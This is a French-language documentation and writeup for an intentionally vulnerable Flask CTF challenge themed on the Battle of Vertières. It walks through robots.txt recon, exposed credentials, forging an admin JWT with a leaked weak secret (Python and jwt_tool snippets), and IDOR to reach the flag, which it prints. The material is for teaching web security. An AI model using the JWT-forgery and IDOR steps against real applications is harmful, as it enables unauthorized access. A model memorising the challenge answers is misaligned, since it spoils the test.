# ⚔ CTF Vertières 1803 — Documentation Complète

## 📋 Vue d'ensemble

Challenge Web de type CTF basé sur la **Bataille de Vertières (18 novembre 1803)**.  
Difficulté : **Intermédiaire** | Catégorie : **Web Security**  
Flag final : `CTF{vertieres_victory_1803}`

---

## 🗂 Structure du projet

```
ctf-vertieres/
├── app.py                  # Application Flask principale
├── requirements.txt        # Dépendances Python
├── users.db                # Base de données SQLite (générée au 1er lancement)
├── static/
│   └── css/
│       └── style.css       # Feuille de style commune
├── templates/
│   ├── base.html           # Template de base (nav, footer)
│   ├── index.html          # Page d'accueil historique
│   ├── login.html          # Page de connexion
│   ├── dashboard.html      # Tableau de bord utilisateur
│   ├── report.html         # Affichage des rapports de bataille
│   ├── unauthorized.html   # Page d'accès refusé (403)
│   └── secret_dir.html     # Listing du répertoire /secret/
└── secret/
    └── (credentials exposés via route Flask)
```

---

## 🚀 Installation & Lancement

### Prérequis
- Python 3.8+
- pip

### Installation

```bash
cd ctf-vertieres
pip install -r requirements.txt
python app.py
```

Le serveur démarre sur **http://localhost:5000**

### Lancement sur Ubuntu (production CTF)

```bash
pip install gunicorn
gunicorn -w 2 -b 0.0.0.0:5000 app:app
```

---

## 🎯 Étapes du Challenge (Writeup)

### Étape 1 — Reconnaissance : robots.txt

**URL :** `http://localhost:5000/robots.txt`

```
User-agent: *
Disallow: /secret/
Disallow: /admin/
```

→ Le fichier `robots.txt` révèle l'existence d'un répertoire `/secret/`.

---

### Étape 2 — Découverte des credentials

**URL :** `http://localhost:5000/secret/`  
**Fichier :** `http://localhost:5000/secret/credentials.txt`

```
username: capois
password: liberty1803
role: user
```

→ Des identifiants et la clé secrète JWT sont exposés.

---

### Étape 3 — Connexion

**URL :** `http://localhost:5000/login`

Se connecter avec :
- Username : `capois`
- Password : `liberty1803`

→ Un cookie `token` (JWT) est déposé dans le navigateur.

---

### Étape 4 — Analyse du JWT

Le cookie contient un token JWT. Le décoder :

```bash
# Extraire le payload (partie du milieu)
echo "VOTRE_JWT" | cut -d'.' -f2 | base64 -d
# ou utiliser https://jwt.io
```

Payload obtenu :
```json
{
  "username": "capois",
  "role": "user",
  "exp": 1234567890,
  "iat": 1234567890
}
```

---

### Étape 5 — Exploitation JWT (Modification de rôle)

La clé secrète `vertieres1803` est faible et exposée dans `/secret/credentials.txt`.

**Avec jwt_tool ou Python :**

```python
import jwt

# Clé secrète (exposée dans /secret/credentials.txt)
SECRET = "vertieres1803"

# Nouveau payload avec role admin
payload = {
    "username": "capois",
    "role": "admin",        # ← Changement clé
    "exp": 9999999999,
    "iat": 1000000000
}

# Générer le nouveau token
new_token = jwt.encode(payload, SECRET, algorithm="HS256")
print(new_token)
```

**Avec jwt_tool :**
```bash
python3 jwt_tool.py TOKEN -T  # Tamper mode
# Changer role: user → admin
# Re-signer avec: vertieres1803
```

**Manuellement dans le navigateur :**
- Ouvrir DevTools → Application → Cookies
- Remplacer la valeur du cookie `token` par le nouveau JWT

---

### Étape 6 — Exploitation IDOR

Maintenant avec le rôle `admin`, accéder aux rapports :

```
GET /battle-report?id=1   → Rapport 1
GET /battle-report?id=2   → Rapport 2
GET /battle-report?id=3   → Rapport 3
GET /battle-report?id=4   → 🏴 FLAG !
```

**URL :** `http://localhost:5000/battle-report?id=4`

→ **FLAG : `CTF{vertieres_victory_1803}`**

---

## 🔓 Vulnérabilités Implémentées

| # | Vulnérabilité | Description | CWE |
|---|---------------|-------------|-----|
| 1 | Information Disclosure | Credentials exposés dans `/secret/credentials.txt` | CWE-200 |
| 2 | Security Misconfiguration | `robots.txt` révèle des chemins sensibles | CWE-16 |
| 3 | Weak JWT Secret | Clé `vertieres1803` facilement bruteforçable | CWE-521 |
| 4 | JWT Privilege Escalation | Modification du claim `role` sans vérification côté serveur | CWE-269 |
| 5 | IDOR | Accès direct aux ressources par ID sans contrôle d'accès adéquat | CWE-639 |
| 6 | Cookie sans HttpOnly | Token JWT lisible par JavaScript | CWE-614 |

---

## 🛠 Configuration CTF

### Points suggérés
- **Recon** (robots.txt + credentials) : 50 pts
- **JWT Manipulation** : 150 pts  
- **IDOR + FLAG** : 300 pts

### Hints disponibles
1. "Certains robots obéissent aux règles... d'autres les lisent."
2. "Base64 n'est pas du chiffrement — décodez votre token."
3. "La clé secrète se trouve quelque part sur ce serveur."
4. "Les IDs des rapports sont-ils vraiment protégés ?"

---

## 📚 Objectifs Pédagogiques

Ce challenge enseigne :
- **Reconnaissance web** : lecture de `robots.txt`, exploration de répertoires
- **Exposition de credentials** : fichiers de configuration accessibles
- **JWT** : structure, décodage, re-signature avec clé connue
- **Escalade de privilèges** : modification de claims JWT
- **IDOR** : Insecure Direct Object Reference, accès par manipulation d'ID

---

*In memoriam — Bataille de Vertières, 18 novembre 1803.*  
*"En avant ! En avant !" — Général François Capois*
